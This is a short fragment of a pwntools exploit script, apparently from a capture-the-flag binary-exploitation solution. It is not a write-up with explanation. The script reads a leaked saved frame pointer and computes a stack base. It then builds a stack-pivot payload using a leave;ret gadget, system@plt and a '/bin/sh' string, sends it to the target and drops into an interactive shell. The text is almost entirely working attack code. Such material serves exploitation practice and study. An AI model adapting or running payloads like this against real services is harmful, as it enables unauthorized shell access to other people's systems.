old_ebp=u32(sh.recv()[:4])
print(hex(old_ebp))

leave_ret=0x080484b8
ebp_base=old_ebp-0x38

payload2=b'a'*4+p32(system_plt)+b'dddd'+p32(ebp_base+0x10)+b'/bin/sh\x00'
payload2=payload2.ljust(0x28,b'p')
payload2+=p32(ebp_base)+p32(leave_ret)

print(payload2)
sh.sendline(payload2)
sh.interactive()
```
